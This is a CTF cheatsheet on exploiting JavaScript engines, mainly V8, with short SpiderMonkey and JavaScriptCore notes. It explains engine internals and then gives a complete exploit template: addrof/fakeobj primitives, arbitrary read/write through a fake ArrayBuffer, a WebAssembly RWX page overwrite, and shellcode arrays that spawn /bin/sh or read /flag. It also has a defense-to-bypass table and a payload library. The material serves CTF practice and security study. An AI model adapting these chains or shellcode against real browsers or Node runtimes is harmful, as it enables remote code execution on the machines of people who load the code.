# Browser / JIT Engine Exploitation — Hard CTF Pwn Cheatsheet

> The most advanced pwn category. Exploit V8 (Chrome/Node) / SpiderMonkey (Firefox) / JavaScriptCore (Safari) / ChakraCore (legacy Edge) via type confusion, JIT compiler bugs, missing bounds checks, or GC bugs. CTF context: usually a **patched JS engine** (V8 is the default) with an intentionally introduced bug — you get the source diff, must craft a JavaScript exploit that pops shell.
> Easy challenge = "find the obvious bug in the diff, get OOB array, write standard exploit". Hard challenge = optimizer-level bug that requires understanding Turbofan's IR, GC barriers, deopt, and V8 sandbox bypasses.
> **Beginner path**: read §0–§4 once. Then go run pwn.college's JIT module. Come back to §5–§9 for advanced primitives. §10 has the universal exploit template.

---

## 0. The mental model (read this first)

Every browser-pwn challenge has 6 walls:

1. **Bug wall** — what's the vulnerability? Type confusion (Smi treated as HeapObject)? Missing bounds check? Use-after-free of JS object? Stale Map after side-effect? GC reordering bug?
2. **Primitive wall** — convert bug to **OOB R/W** in the JS heap. Almost every chain starts here.
3. **addrof/fakeobj wall** — `addrof(obj)` returns the in-memory address of obj. `fakeobj(addr)` returns an object whose memory layout is whatever's at addr. The TWO universal primitives.
4. **AAR/AAW wall** — Arbitrary Address Read / Arbitrary Address Write in process memory using addrof + fakeobj.
5. **Shellcode wall** — WebAssembly compiles to native code in an RWX page. Overwrite it.
6. **Sandbox wall** (rare in CTF) — V8 sandbox / pointer compression limits address space. CTF often disables this; real Chrome requires renderer-sandbox escape next.

### Signals it's a browser/JIT challenge

- Challenge gives you a `d8` binary (V8 shell), a `chrome`, or `js` (SpiderMonkey).
- README says "find the bug in the patch and pop a shell".
- A `CHANGES.diff` or `patch.diff` file showing the introduced bug.
- A `flag.txt` or `/flag` accessible to the JS process.
- Engine run with `--allow-natives-syntax` (gives you `%DebugPrint`, `%OptimizeFunctionOnNextCall`, etc.).
- The wrapper script binds `d8` to a port via socat — you submit JS, it runs and returns output.

### Identification quick probes

```javascript
// Are we in V8?
%DebugPrint({});                                // works → V8 with --allow-natives-syntax
typeof Function.prototype.toString.call(Map);    // gives engine hints

// Are we in d8 specifically?
typeof readline;                                  // function in d8; undefined in browser

// Print version
console.log(JSON.stringify(performance));
```

---

## 1. V8 internals — the 30-minute crash course you must know

### 1.1 Tagged values (the central concept)

V8 represents every JS value as a 64-bit "tagged pointer":

```
Smi (small integer): low bit 0   →  value = (uintptr >> 1) on 32-bit systems
                                 →  on 64-bit (pre-pointer-compression): value << 32 in top 32 bits
HeapObject pointer:  low bit 1   →  actual_address = (tagged - 1)
```

**With pointer compression (V8 default since ~2020):** addresses are 32-bit offsets from a base. Values are 32 bits each in slots. Smi = `value << 1`. HeapObject = `compressed_offset | 1`.

To get the full pointer: `isolate_base + compressed_offset`.

### 1.2 Float representation (NaN-boxing trick)

In V8's "double array" mode, an Array of floats is a contiguous block of 64-bit doubles. JavaScript can read/write doubles natively. This is the bridge between JS and raw 64-bit memory.

To convert between JS number (double) and 64-bit raw:

```javascript
let abuf = new ArrayBuffer(8);
let f64  = new Float64Array(abuf);
let u32  = new Uint32Array(abuf);

function f2i(f) {                                 // float → BigInt 64
    f64[0] = f;
    return BigInt(u32[0]) | (BigInt(u32[1]) << 32n);
}
function i2f(i) {                                 // BigInt 64 → float
    u32[0] = Number(i & 0xffffffffn);
    u32[1] = Number(i >> 32n);
    return f64[0];
}
```

Use these conversions throughout V8 exploits.

### 1.3 Hidden classes (Maps)

Every object has a "Map" — its hidden class. Same shape (same fields in same order) = same Map. JIT optimizes based on Map.

```javascript
let a = {x: 1, y: 2};        // Map_A
let b = {x: 1, y: 2};        // also Map_A (same shape)
b.z = 3;                      // Map_B (transitioned)
%HaveSameMap(a, b);           // false now
```

Bugs sometimes let you swap a Map → object behavior changes.

### 1.4 Elements kinds

Arrays in V8 have an "elements kind":

- `PACKED_SMI_ELEMENTS` — contiguous Smi values.
- `PACKED_DOUBLE_ELEMENTS` — contiguous Float64.
- `PACKED_ELEMENTS` — contiguous tagged pointers (HeapObjects).
- `HOLEY_*` — same but with holes (undefined slots).

Mixing kinds (e.g., assigning a Float to a PACKED_SMI array) triggers a "transition" that copies the array. Bugs in transitions = classic V8 vuln.

```javascript
let a = [1, 2, 3];           // PACKED_SMI_ELEMENTS
a[3] = 4.4;                  // transitions to PACKED_DOUBLE_ELEMENTS
a[4] = {};                   // transitions to PACKED_ELEMENTS
```

### 1.5 The JIT pipeline

```
Source → Parser → AST → Bytecode (Ignition) → [run, gather feedback] → IR (Turbofan) → Optimized machine code
                                                                            ↓ (if assumption violated)
                                                                            Deoptimize → bytecode interpreter
```

Turbofan makes **type-feedback-based assumptions**: "this function always receives a Smi here", "this array is always PACKED_SMI". If a later call breaks the assumption without proper deopt, you have a type confusion.

### 1.6 Optimizing → bug surface

Most CTF V8 bugs are in the optimizer (Turbofan IR passes):
- **Bounds check elimination** — optimizer proves `i < arr.length`, removes the check; bug = proof is wrong.
- **Range analysis** — optimizer narrows variable range; bug = range too tight.
- **Side-effect modeling** — optimizer thinks operation is pure; bug = side effects allow Map change mid-op.
- **TypedArray vs Array confusion** — same data, different bounds semantics.

### 1.7 V8 sandbox / pointer compression

Modern V8 includes a "sandbox" that uses pointer compression + bounds-checked accesses on the V8 heap. This means *even with AAR/AAW in V8's heap*, you can't directly read process memory.

To **escape the V8 sandbox**, you need an additional primitive: typically a WebAssembly RWX page (which lives outside the sandbox, in the wasm code region).

CTF challenges often DISABLE the sandbox (`--no-sandbox`) for simplicity. Always check `process.config` or run args.

### 1.8 Useful native syntax (with `--allow-natives-syntax`)

```javascript
%DebugPrint(obj);                              // dump object structure
%SystemBreak();                                // SIGTRAP → drops to gdb
%HaveSameMap(a, b);                            // true if same Map
%OptimizeFunctionOnNextCall(f);                // force Turbofan compile
%PrepareFunctionForOptimization(f);            // needed before OFNC in modern V8
%NeverOptimizeFunction(f);
%DeoptimizeFunction(f);
%CollectGarbage("minor");                      // run GC
%MapToString(obj);                             // print Map info
%HeapObjectVerify(obj);
%StringToArray(s);
%ArrayBufferDetach(buf);
%FunctionGetName(f);
```

These are gold for debugging exploits. Drop into `gdb d8` for full visibility.

---

## 2. Tooling — environment setup

### 2.1 Build V8 yourself (essential for serious CTF)

```bash
# Get depot_tools
git clone https://chromium.googlesource.com/chromium/tools/depot_tools.git
export PATH=$PATH:`pwd`/depot_tools

# Fetch V8
mkdir v8 && cd v8
fetch v8
cd v8
git checkout <commit_sha>                       # match challenge commit if provided

# Apply challenge patch
git apply ./challenge.patch

# Build debug + release
gn gen out/x64.debug --args='target_cpu="x64" v8_optimized_debug=true is_debug=true'
ninja -C out/x64.debug d8

gn gen out/x64.release --args='target_cpu="x64" is_debug=false'
ninja -C out/x64.release d8
```

Use **debug** build for exploit development (slow but `%DebugPrint` gives full info). Use **release** to verify the exploit works against the actual challenge target.

### 2.2 Inline debug build flags

```bash
# Useful for hunting bugs in optimizer:
out/x64.debug/d8 \
    --trace-turbo                              # dump IR per phase
    --trace-turbo-graph                         # detailed Turbo log
    --trace-deopt                                # deoptimization events
    --print-opt-code                             # dump JIT'd machine code
    --print-bytecode                             # dump bytecode
    --allow-natives-syntax
    --no-sandbox                                 # disable V8 sandbox (CTF)
    --no-untrusted-code-mitigations
```

### 2.3 Gdb V8 setup

```bash
gdb out/x64.debug/d8
(gdb) b v8::internal::JsonStringifier::Result
(gdb) source v8/tools/gdbinit                   # V8 gdb helpers
(gdb) job <ptr>                                  # print V8 object
(gdb) jh <ptr>                                   # print HeapObject
(gdb) jco <ptr>                                  # print code object
```

### 2.4 d8 invocation tips

```bash
d8 --allow-natives-syntax exploit.js
echo "console.log(1+1)" | d8 -                  # read from stdin
d8 -e "console.log(1+1)"                         # one-liner
```

---

## 3. The standard primitive chain (memorize)

Every modern V8 exploit follows the same 6 stages. Memorize this skeleton.

```
Bug
 ↓
OOB R/W in JS heap (e.g., float-array OOB)
 ↓
addrof(obj) — leak JS object's address
fakeobj(addr) — interpret address as JS object
 ↓
Arbitrary R/W within JS heap (via fake ArrayBuffer / fake TypedArray)
 ↓
[If V8 sandbox disabled] Arbitrary R/W in process memory
 ↓
WebAssembly RWX page — write shellcode
 ↓
Call WASM function → execute shellcode → shell
```

### 3.1 Universal helpers (paste at top of every V8 exploit)

```javascript
'use strict';

let abuf = new ArrayBuffer(8);
let f64  = new Float64Array(abuf);
let u32  = new Uint32Array(abuf);
let u8   = new Uint8Array(abuf);

function f2i(f) {
    f64[0] = f;
    return BigInt(u32[0]) | (BigInt(u32[1]) << 32n);
}
function i2f(i) {
    u32[0] = Number(i & 0xffffffffn);
    u32[1] = Number(i >> 32n);
    return f64[0];
}
function f2i_lo(f) { f64[0] = f; return u32[0]; }
function f2i_hi(f) { f64[0] = f; return u32[1]; }

function hex(x) { return '0x' + x.toString(16); }
```

### 3.2 Bug → OOB array (example pattern)

A common patched bug: optimizer assumes `arr.length` is bounded but actually allows it to grow.

```javascript
function buggy() {
    let arr = [1.1, 2.2, 3.3, 4.4];
    // ... trigger optimizer ...
    %OptimizeFunctionOnNextCall(buggy);
    // ... abuse bug to read arr[10] which is OOB ...
    return arr;
}

%PrepareFunctionForOptimization(buggy);
buggy(); buggy();
let oob = buggy();        // optimized; bug fires; arr is now reading beyond bounds
```

The specific way depends on the patched bug. Read the diff carefully.

### 3.3 addrof / fakeobj construction (the classic pair)

Assume the OOB primitive gives you two arrays that ALIAS each other's memory — one of doubles (`float_arr`), one of objects (`obj_arr`). They overlap by 1 slot.

```javascript
let float_arr = [1.1, 2.2, 3.3];                  // PACKED_DOUBLE_ELEMENTS
let obj_arr   = [{}, {}, {}];                      // PACKED_ELEMENTS

// Use bug to make them overlap (e.g., OOB index in float_arr reaches obj_arr's element pointer)

function addrof(obj) {
    obj_arr[0] = obj;                              // store obj's pointer
    return f2i(float_arr[OOB_INDEX]);              // read same slot as float → pointer value
}

function fakeobj(addr) {
    float_arr[OOB_INDEX] = i2f(addr);              // write address as float
    return obj_arr[0];                              // read same slot as obj → fake object
}
```

### 3.4 AAR/AAW via fake ArrayBuffer

To get arbitrary R/W, build a fake ArrayBuffer object in memory:

```
ArrayBuffer layout (V8 internal):
  +0x00: Map pointer
  +0x08: properties
  +0x10: elements
  +0x18: byte_length          ← we'll set this huge
  +0x20: backing_store_ptr    ← we'll point this anywhere
  ...
```

Build a fake ArrayBuffer:

```javascript
// Allocate a Float64Array (we'll repurpose it)
let real_ab = new ArrayBuffer(0x1000);
let real_ab_addr = addrof(real_ab);

// Read its Map pointer (we need a valid Map for our fake)
let map = ... // read first 8 bytes of real_ab

// Construct fake ArrayBuffer header at a controlled location
let fake_header = new Float64Array(0x10);
fake_header[0] = i2f(map);                          // map
fake_header[1] = i2f(0n);                            // properties (NULL ok)
fake_header[2] = i2f(0n);                            // elements
fake_header[3] = i2f(0xffffffffffn);                 // byte_length: huge
fake_header[4] = i2f(target_address);                // backing_store_ptr

let fake_header_addr = addrof(fake_header);
let fake_ab = fakeobj(fake_header_addr + 16);        // +16 to skip Float64Array's own header

let dv = new DataView(fake_ab);
dv.getUint8(0);                                       // reads at target_address!
dv.setUint8(0, 0x41);                                 // writes!
```

Each engine version has different ArrayBuffer field layouts. Use `%DebugPrint` to dump and figure out offsets.

### 3.5 V8 sandbox bypass via WASM

The V8 sandbox restricts what AAR/AAW can touch. But WASM modules compile to native code in an RWX region OUTSIDE the sandbox.

```javascript
let wasm_code = new Uint8Array([
    0x00,0x61,0x73,0x6d, 0x01,0x00,0x00,0x00,        // \0asm 01000000  (magic + version)
    0x01,0x07, 0x01,0x60,0x02,0x7f,0x7f,0x01,0x7f,    // type section: (i32, i32) -> i32
    0x03,0x02, 0x01,0x00,                              // func section
    0x07,0x07, 0x01,0x03,'a','d','d', 0x00,0x00,      // export "add"
    0x0a,0x09, 0x01,0x07,0x00, 0x20,0x00, 0x20,0x01, 0x6a, 0x0b,  // code: get_local 0, 1, i32.add, end
]);

let wasm_mod  = new WebAssembly.Module(wasm_code);
let wasm_inst = new WebAssembly.Instance(wasm_mod);
let wasm_fn   = wasm_inst.exports.add;

// Find the RWX code page
let fn_addr   = addrof(wasm_fn);
let shared_fn = read64(fn_addr + 0x18);                // SharedFunctionInfo offset (varies)
let wasm_code_addr = read64(shared_fn + 0xN);          // → RWX page

// Write shellcode there
let shellcode = new Uint8Array([
    0x48,0x31,0xff,                                    // xor rdi, rdi
    0x48,0x31,0xf6,                                    // xor rsi, rsi
    0x48,0x31,0xd2,                                    // xor rdx, rdx
    0xb8,0x3b,0x00,0x00,0x00,                          // mov eax, 59 (execve)
    0x48,0xbb, 0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00, // mov rbx, "/bin/sh\0"
    0x53, 0x48,0x89,0xe7,                              // push rbx; mov rdi, rsp
    0x0f,0x05,                                          // syscall
]);

for (let i = 0; i < shellcode.length; i++) {
    write8(wasm_code_addr + BigInt(i), shellcode[i]);
}

// Call → runs shellcode
wasm_fn();
```

This is the **universal endgame** of V8 CTF exploits.

---

## 4. Anatomy of each common bug class

### 4.1 Bounds check elimination bug

Optimizer proves `i < arr.length` always holds, removes check. Bug: proof relies on a side-effect-free assumption that's actually side-effectful.

```javascript
function f(arr, i) {
    let len = arr.length;                          // optimizer notes len
    let proxy = new Proxy({}, {get: () => {       // side effect!
        arr.length = 0;                            // shrinks arr
        return 0;
    }});
    let x = +proxy;                                // triggers Proxy getter
    return arr[i];                                  // optimizer thinks i < len; not anymore!
}
```

The optimizer cached `len` but failed to invalidate on the side effect.

### 4.2 Type confusion via range analysis

Optimizer narrows variable to "always Smi". Bug: through some path, the variable is actually HeapObject. Optimized code treats HeapObject as Smi → unmasking pointer.

```javascript
function f(x) {
    let y = x | 0;                                  // optimizer: y is int32
    // ... but bug allows y to become double/object ...
    return y;                                        // optimizer skips type check on return
}
```

### 4.3 Map confusion

Two objects with different Maps but accessed as if same.

```javascript
let a = {x: 1, y: 2};
let b = {x: 1, y: 2, z: 3};
function f(o) {
    return o.x;                                     // optimizer expects Map of a
}
f(a); f(a); %OptimizeFunctionOnNextCall(f); f(a);
// Now Turbofan inlines based on a's Map. If you pass b without proper guard:
f(b);                                                // reads at wrong offset!
```

### 4.4 GC bug

```javascript
function f() {
    let arr = [1.1, 2.2];
    let leak;
    {
        let temp = [{}, {}];
        leak = addrof(temp);
        // GC runs; temp freed; memory reused
    }
    // Use leak to access (now-freed) memory
}
```

### 4.5 Side-effect mismatch

Optimizer thinks `Array.prototype.push` is side-effect-free for elimination. Bug: push triggers a `Symbol.toPrimitive` callback.

---

## 5. Universal exploit template — complete V8 chain

```javascript
'use strict';

// === Universal helpers ===
let abuf = new ArrayBuffer(8);
let f64  = new Float64Array(abuf);
let u32  = new Uint32Array(abuf);
function f2i(f){ f64[0]=f; return BigInt(u32[0])|(BigInt(u32[1])<<32n); }
function i2f(i){ u32[0]=Number(i&0xffffffffn); u32[1]=Number(i>>32n); return f64[0]; }
function hex(x){return '0x'+x.toString(16);}

// === STAGE 1: trigger the patched bug ===
function trigger_bug() {
    // CHALLENGE-SPECIFIC: replace with the actual bug trigger from the diff.
    // Example: a function whose optimizer pass has an off-by-one in bounds analysis.
    let arr = [1.1, 1.1, 1.1, 1.1];
    function vuln(a, idx) {
        // ... patched code path ...
        return a[idx];
    }
    %PrepareFunctionForOptimization(vuln);
    vuln(arr, 0); vuln(arr, 0);
    %OptimizeFunctionOnNextCall(vuln);
    // Trigger the bug, returns oob primitive
    return arr;
}

let oob = trigger_bug();

// === STAGE 2: addrof / fakeobj ===
let victim_obj_arr = [{}, {}];
let victim_float_arr = [1.1, 2.2];

// CHALLENGE-SPECIFIC: figure out the OOB index that aliases the two arrays.
const OOB_IDX = ... ;

function addrof(obj) {
    victim_obj_arr[0] = obj;
    return f2i(oob[OOB_IDX]);
}

function fakeobj(addr) {
    oob[OOB_IDX] = i2f(addr);
    return victim_obj_arr[0];
}

// Sanity check
let testobj = {marker: 0xdeadbeef};
console.log('addrof:', hex(addrof(testobj)));

// === STAGE 3: AAR/AAW via fake ArrayBuffer ===
let arb_buf = new ArrayBuffer(0x10);
let arb_view = new DataView(arb_buf);

let buf_addr = addrof(arb_buf);
console.log('arb_buf @', hex(buf_addr));

// Read out the Map (we need it for our fake)
let real_map = f2i(oob[/* read first qword of arb_buf */]);

// Build fake AB inline (we use a Float64Array to hold the fake bytes)
let fake_storage = [
    i2f(real_map),                       // [0] map
    i2f(0n),                              // [1] properties
    i2f(0n),                              // [2] elements
    i2f(0xffffffffn),                     // [3] byte_length (huge)
    i2f(0xdeadbeefn),                     // [4] backing_store (we'll set this)
    i2f(0n),
    i2f(0n),
];
let fake_storage_addr = addrof(fake_storage);
let fake_ab = fakeobj(fake_storage_addr + 0x10n);   // offset past Array's own header

let fake_dv = new DataView(fake_ab);

function read64(addr) {
    fake_storage[4] = i2f(BigInt(addr));
    let lo = fake_dv.getUint32(0, true);
    let hi = fake_dv.getUint32(4, true);
    return BigInt(lo) | (BigInt(hi) << 32n);
}

function write64(addr, value) {
    fake_storage[4] = i2f(BigInt(addr));
    fake_dv.setUint32(0, Number(BigInt(value) & 0xffffffffn), true);
    fake_dv.setUint32(4, Number(BigInt(value) >> 32n), true);
}

function write_bytes(addr, bytes) {
    fake_storage[4] = i2f(BigInt(addr));
    for (let i = 0; i < bytes.length; i++) {
        fake_dv.setUint8(i, bytes[i]);
    }
}

// === STAGE 4: WebAssembly RWX ===
const wasm_bytes = new Uint8Array([
    0x00,0x61,0x73,0x6d, 0x01,0x00,0x00,0x00,
    0x01,0x05, 0x01,0x60,0x00,0x01,0x7f,
    0x03,0x02, 0x01,0x00,
    0x07,0x08, 0x01,0x04,'m','a','i','n', 0x00,0x00,
    0x0a,0x06, 0x01,0x04,0x00, 0x41,0x2a, 0x0b,
]);
let wasm_mod = new WebAssembly.Module(wasm_bytes);
let wasm_inst = new WebAssembly.Instance(wasm_mod);
let wasm_fn = wasm_inst.exports.main;

let fn_addr = addrof(wasm_fn);
console.log('wasm_fn @', hex(fn_addr));

// Walk to RWX code page (offsets vary per V8 version — adjust)
let shared_info = read64(fn_addr + 0x18n);
let wasm_data   = read64(shared_info + 0x08n);
// ... eventually a pointer to RWX page ...
let code_addr = read64(wasm_data + 0x60n);
console.log('RWX code @', hex(code_addr));

// === STAGE 5: write shellcode ===
const shellcode = [
    0x6a,0x3b, 0x58,                                 // push 0x3b; pop rax
    0x48,0xbb, 0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00, // mov rbx, "/bin/sh\0"
    0x53,                                             // push rbx
    0x48,0x89,0xe7,                                  // mov rdi, rsp
    0x31,0xf6,                                        // xor esi, esi
    0x31,0xd2,                                        // xor edx, edx
    0x0f,0x05,                                        // syscall
];
write_bytes(Number(code_addr), shellcode);

// === STAGE 6: trigger ===
wasm_fn();
```

This template is a SCAFFOLD. Real challenges require challenge-specific fills (the bug trigger, OOB index, V8 version offsets).

---

## 6. Specific known V8 chains

### 6.1 CVE-2017-5121 — OOB write in Array.prototype.push

Classic. Modern CTF often re-introduces variants.

### 6.2 CVE-2018-17463 — Object.entries map confusion

Useful learning chain.

### 6.3 CVE-2020-6418 — TypedArray.fill side effect

Optimizer assumed `fill` doesn't trigger callbacks; in fact, accessing `length` through a Proxy does.

### 6.4 CVE-2022-1262 — Off-by-one in `RegExp.prototype.replace`

OOB read into String.

### 6.5 Issue-1380404 — ArrayPrototypePush hole

Push to packed array transitions to holey; bug if optimizer doesn't notice.

### 6.6 CVE-2023-3079 — Type confusion in MaglevPrintGraph

Recent Maglev compiler bug.

### 6.7 Other engine equivalents

- **SpiderMonkey** — `js` shell from Firefox. Different IR (IonMonkey).
- **JavaScriptCore** — `jsc` shell from Safari. Different IR (DFG/FTL).
- **Hermes** (React Native) — limited; smaller attack surface.

Each engine has its own internals; CTF challenges nearly always specify which.

---

## 7. SpiderMonkey-specific notes (Firefox)

If challenge uses `js` (SpiderMonkey):

```bash
# Build from mozilla-central:
cd mozilla-central/js/src
./mach build
```

### 7.1 Native helpers

```javascript
gc();                                              // force GC
oomTest(fn);                                       // OOM testing
print();                                            // console
quit();
performance.now();
```

### 7.2 Object representation differences

SpiderMonkey uses **NaN-boxing** more aggressively. Doubles are stored as raw IEEE 754 in the upper bits. Smis use specific NaN patterns.

### 7.3 Optimizer

IonMonkey + Warp — similar concepts to Turbofan but different IR. Bugs differ.

### 7.4 Resources

- **saelo's pwn.cs.brown.edu** writeups (SpiderMonkey).
- **Pwn2own SpiderMonkey writeups**.

---

## 8. JavaScriptCore-specific notes (Safari)

If challenge uses `jsc`:

```bash
# Build WebKit + JSC
git clone git://git.webkit.org/WebKit.git
cd WebKit && Tools/Scripts/build-jsc
```

### 8.1 Native helpers

```javascript
$vm.print()                                        // dump info
$vm.gc()
$vm.setUserPreferredLanguages()
describe(obj);                                      // print structure
```

### 8.2 Object representation

JSC uses **butterfly** layout: object has indexed properties on one side and named on the other, growing in opposite directions.

### 8.3 DFG/FTL JIT

Two-tier optimizer. Bugs in either.

---

## 9. Bypassing V8 sandbox (post-2022)

The V8 sandbox was rolled out incrementally. Bypasses include:

### 9.1 WASM trick

Already covered (§3.5). WASM RWX page lives outside the sandbox.

### 9.2 Pointer compression base leak

If you can read the V8 isolate base via a leak (e.g., addrof on a known object + math), you can compute absolute addresses.

### 9.3 External pointer table

V8 sandbox uses an "external pointer table" — array of process-memory pointers indexed by tags. Get an index, read the table, leak any process pointer.

### 9.4 NaCl / WASM-jit cooperative bug

Older sandbox bugs; reference CTF writeups.

### 9.5 V8 heap layout knowledge

V8 isolate is mapped at fixed offset to heap; predictable.

---

## 10. Recent CTF V8 archetypes (2023–2026)

| Pattern | Setup | Win |
|---|---|---|
| **Patched bounds-check elimination** | optimizer fails to invalidate on side effect | OOB R/W → addrof → AAW → WASM RWX |
| **Type confusion in `Array.prototype.X`** | optimizer assumes too much | float-pointer confusion |
| **Inline cache pollution** | similar Maps, wrong inline-cache | call wrong handler |
| **Map transition race** | side-effecting prototype change | confused field offsets |
| **JIT-spray** | predict JIT code location | write shellcode via huge constants |
| **WASM RWX overwrite** | universal endgame | execute shellcode |
| **Pointer-compression base leak** | first stage of sandbox bypass | compute absolute addresses |
| **Smi tag confusion** | optimizer treats HeapObject as Smi | leak raw pointer |
| **Length-confusion via length= setter** | callback bypasses guard | OOB array |
| **GC race with side-effect** | object freed mid-use | UAF in JS heap |
| **fakeobj for fake Map** | construct fake hidden class | redirect property access |
| **WASM `Tables` overflow** | overflow function-pointer table | corrupt indirect call |
| **Maglev compiler bug** | modern V8's middle-tier | new attack surface |
| **Sparkplug bug** | baseline JIT | rarely targeted |
| **SharedArrayBuffer + race** | multi-thread JS | timing races |

---

## 11. Decision tree (top-down per browser challenge)

```
1. Read challenge files:
   ├─ Source diff? → read carefully; identify modified function.
   ├─ d8 binary only? → harder; need to spot the diff via reversing.

2. Locate the bug:
   ├─ Optimizer change → likely type confusion
   ├─ Stub change → likely side-effect bug
   ├─ Property access change → likely Map confusion
   ├─ Bytecode change → may give direct primitive
   ├─ GC change → use-after-free

3. Build OOB primitive:
   ├─ Optimize victim function
   ├─ Trigger the bug
   ├─ Verify with %DebugPrint that you read/wrote beyond array

4. Build addrof/fakeobj:
   ├─ Float-array OOB → addrof via storing object as float
   ├─ Object-array OOB → fakeobj via storing float as object
   ├─ Both → AAR/AAW

5. Build AAR/AAW:
   ├─ Fake ArrayBuffer with controlled backing_store
   ├─ Use DataView for byte-level R/W

6. Execute shellcode:
   ├─ Create WASM instance
   ├─ Find RWX code page
   ├─ Overwrite with execve("/bin/sh") shellcode
   ├─ Call wasm function

7. Get flag.
```

---

## 12. Defenses → bypasses quick map

| Defense | Bypass |
|---|---|
| V8 sandbox (pointer compression isolation) | WASM RWX page (outside sandbox); leak external pointer table |
| `--no-sandbox` is OFF (sandbox enabled) | Need sandbox escape primitive |
| CFI in JIT'd code | Find allowed indirect call targets; WASM still works |
| Heap shape integrity checks | Use only matching Map; AAW within heap |
| RWX-page allocator hardening | Use WASM's RWX; find spray window |
| Renderer-process sandbox (real Chrome) | Need additional sandbox-escape exploit (out of scope CTF usually) |
| Pointer authentication (PAC on ARM) | Find PAC-unprotected gadgets; ARM-specific |
| Constant blinding in JIT | Spray longer / encoded constants |

---

## 13. Payload library

### 13.1 Universal V8 helpers

```javascript
let abuf = new ArrayBuffer(8);
let f64 = new Float64Array(abuf);
let u32 = new Uint32Array(abuf);
function f2i(f){f64[0]=f;return BigInt(u32[0])|(BigInt(u32[1])<<32n);}
function i2f(i){u32[0]=Number(i&0xffffffffn);u32[1]=Number(i>>32n);return f64[0];}
function hex(x){return '0x'+x.toString(16);}
function log(m,v){console.log(m, typeof v==='bigint'?hex(v):v);}
```

### 13.2 Minimal WASM module that returns 42

```javascript
const wasm_bytes = new Uint8Array([
    0x00,0x61,0x73,0x6d, 0x01,0x00,0x00,0x00,
    0x01,0x05, 0x01,0x60,0x00,0x01,0x7f,
    0x03,0x02, 0x01,0x00,
    0x07,0x08, 0x01,0x04,'m','a','i','n', 0x00,0x00,
    0x0a,0x06, 0x01,0x04,0x00, 0x41,0x2a, 0x0b,
]);
```

### 13.3 Larger WASM with more space (~256 bytes)

```javascript
const wasm_bytes = new Uint8Array([
    0x00,0x61,0x73,0x6d, 0x01,0x00,0x00,0x00,
    0x01,0x05, 0x01,0x60,0x00,0x01,0x7f,
    0x03,0x02, 0x01,0x00,
    0x07,0x08, 0x01,0x04,'m','a','i','n', 0x00,0x00,
    // Larger code section with nops to give shellcode room
    0x0a, 0xff,0x01, 0x01, 0xfb,0x01, 0x00,
    ...new Array(0xf0).fill(0x01),    // many `nop` instructions
    0x41,0x2a, 0x0b
]);
```

### 13.4 execve("/bin/sh") shellcode (x86_64)

```javascript
const sc = [
    0x6a,0x3b, 0x58,                                 // push 59; pop rax
    0x48,0xbb, 0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00,
    0x53,                                             // push rbx
    0x48,0x89,0xe7,                                  // mov rdi, rsp
    0x31,0xf6,                                        // xor esi, esi
    0x31,0xd2,                                        // xor edx, edx
    0x0f,0x05,                                        // syscall
];
```

### 13.5 ORW shellcode (when execve blocked)

```javascript
const orw = [
    // open("/flag", 0)
    0x48,0x31,0xc0, 0x50,
    0x48,0xb8, 0x2f,0x66,0x6c,0x61,0x67,0x00,0x00,0x00,
    0x50, 0x48,0x89,0xe7, 0x31,0xf6, 0xb0,0x02, 0x0f,0x05,
    // read(fd, rsp, 0x100)
    0x48,0x89,0xc7, 0x48,0x89,0xe6, 0xba,0x00,0x01,0x00,0x00,
    0x48,0x31,0xc0, 0x0f,0x05,
    // write(1, rsp, 0x100)
    0x48,0x89,0xc2, 0xbf,0x01,0x00,0x00,0x00, 0x48,0x89,0xe6,
    0xb8,0x01,0x00,0x00,0x00, 0x0f,0x05,
];
```

### 13.6 Quick debug template

```javascript
function debug(name, val) {
    if (typeof val === 'bigint') {
        console.log(`[+] ${name}: 0x${val.toString(16)}`);
    } else if (typeof val === 'object') {
        console.log(`[+] ${name}:`);
        %DebugPrint(val);
    } else {
        console.log(`[+] ${name}: ${val}`);
    }
}
```

### 13.7 Auto-pwn helper

```javascript
function pwn(addrof, fakeobj, read64, write64) {
    // ... auto WASM RWX exploit using primitives ...
    let wasm = new WebAssembly.Instance(new WebAssembly.Module(wasm_bytes));
    let f = wasm.exports.main;
    let f_addr = addrof(f);
    // Walk to RWX
    let shared = read64(f_addr + 0x18n);
    let trusted = read64(shared + 0x10n);
    let code_entry = read64(trusted + 0x10n);
    for (let i = 0; i < shellcode.length; i++) {
        write8(code_entry + BigInt(i), shellcode[i]);
    }
    f();
}
```

---

## 14. Pre-attack recon checklist

1. **Read the diff carefully** — usually <100 lines. The bug is exactly one of those changes.
2. **Identify what assumption broke**: bounds, type, side-effect, Map, range, GC.
3. **Build trigger script** — minimal JS that exercises the bug, optimized.
4. **Verify with `%DebugPrint`** — print the corrupted object after trigger.
5. **Inspect V8 layout in debugger** — `gdb d8`, dump ArrayBuffer/Map struct.
6. **Find OOB index** that aliases your float/object arrays.
7. **Verify addrof/fakeobj** with a marker object.
8. **Verify AAR/AAW** by reading/writing a known address.
9. **Build WASM RWX path** — find offsets to the code page.
10. **Test shellcode locally** before flag run.

---

## 15. Common gotchas

- **Pointer compression**: V8 uses 32-bit slots in compressed mode. `f2i` gives you 64 bits — only low 32 are usable as a JS-heap pointer. Adjust your `i2f`/`f2i` accordingly per version.
- **Sandbox enabled?** Check `--no-sandbox` flag. If sandbox is on, you need WASM RWX, can't AAW arbitrary process addresses.
- **`%PrepareFunctionForOptimization` is required** before `%OptimizeFunctionOnNextCall` in modern V8.
- **Optimizer triggers asynchronously** — call the function many times before optimization fires.
- **GC can move your objects** — `%CollectGarbage` and then re-read addresses.
- **Maglev** (mid-tier) and **Turbofan** (top-tier) — different JIT levels. Force Turbofan with `%OptimizeFunctionOnNextCall`.
- **Don't use `console.log` during exploit** — may trigger GC or reshape objects. Use `%DebugPrint` instead.
- **Smi values fit in 32 bits on 64-bit V8** (with pointer compression) — top 32 bits are zero. Don't confuse.
- **`Float64Array` byte order on x86_64**: little-endian.
- **WASM minimum module size**: ~50 bytes. Use the 4-instruction `return 42` module as base.
- **For real Chrome (not d8)**: sandbox escape is a SEPARATE chain. CTF rarely requires.
- **For Hermes (React Native)**: very limited primitives; treat as harder.
- **Always read challenge's `run.sh`** — flags like `--no-sandbox`, `--turbo-disable`, `--mock-arraybuffer-allocator` change strategy.
- **JIT'd code addresses change per run** — exploit must compute, not hardcode.
- **`Object.assign` and similar can trigger Map transitions** unexpectedly.
- **SharedArrayBuffer** allows multi-threaded JS; race conditions on shared state are exploitable.

---

## 16. Sources

